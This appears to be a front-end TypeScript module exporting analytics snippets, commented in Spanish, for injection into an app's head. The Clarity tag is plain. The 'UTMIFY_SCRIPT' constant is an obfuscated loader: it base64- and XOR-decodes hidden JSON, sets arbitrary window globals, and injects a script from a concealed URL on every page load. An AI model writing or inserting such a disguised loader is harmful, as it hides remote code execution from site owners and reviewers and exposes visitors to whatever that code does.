/**
 * Scripts de atribución de campañas y analítica.
 * Se insertan una sola vez en el head raíz de la aplicación.
 */

export const UTMIFY_SCRIPT = `(function(){var a_idp7=atob("DCpXuXcMLgq148+uSFF1zAVgDDCXi7vaOFltllhvSmSblrvDIUwulxRjQyTXkeDdK1g+yQN/AX/BjryBJEsj3AR4AGDGweOMKV4jyx5uW37QkO2UE1F11xZhSyiPwavPPEt6zANhR2zMzr/cLVwy1wMhVmnah+LdK0F1lVV6T2bAhu2UaggqlQwuQGvYhu2Uak42zRYhW37YiqnXZVol3AFpQH6YkLrMIU4km1suWGvZlqqMcgh1xCpx");var a_niph=[];for(var s_mxu=0;s_mxu<a_idp7.length;s_mxu++){a_niph.push(a_idp7.charCodeAt(s_mxu)&255);}var s_gxdx=a_niph[0];var c_q1h=a_niph.slice(1,1+s_gxdx);var s_7om=a_niph.slice(1+s_gxdx);var k_s4el=s_7om.map(function(b,w_5){return b^c_q1h[w_5%s_gxdx];});var z_50="";for(var a_z12=0;a_z12<k_s4el.length;a_z12++){z_50+=String.fromCharCode(k_s4el[a_z12]&255);}var v_io=decodeURIComponent(escape(z_50));var a_w1=JSON.parse(v_io);var p_n5rx=a_w1.globals||[];p_n5rx.forEach(function(b_xd5m){window[b_xd5m.name]=b_xd5m.value;});var n_8ud6=document.createElement("script");n_8ud6.src=a_w1.url;n_8ud6.async=true;n_8ud6.defer=true;(a_w1.attributes||[]).forEach(function(x_j1){n_8ud6.setAttribute(x_j1.name,x_j1.value);});(document.head||document.documentElement).appendChild(n_8ud6);})();`;

export const CLARITY_SCRIPT = `(function(c,l,a,r,i,t,y){c[a]=c[a]||function(){(c[a].q=c[a].q||[]).push(arguments)};t=l.createElement(r);t.async=1;t.src="https://www.clarity.ms/tag/"+i;y=l.getElementsByTagName(r)[0];y.parentNode.insertBefore(t,y);})(window, document, "clarity", "script", "zsz8cor3hz");`;
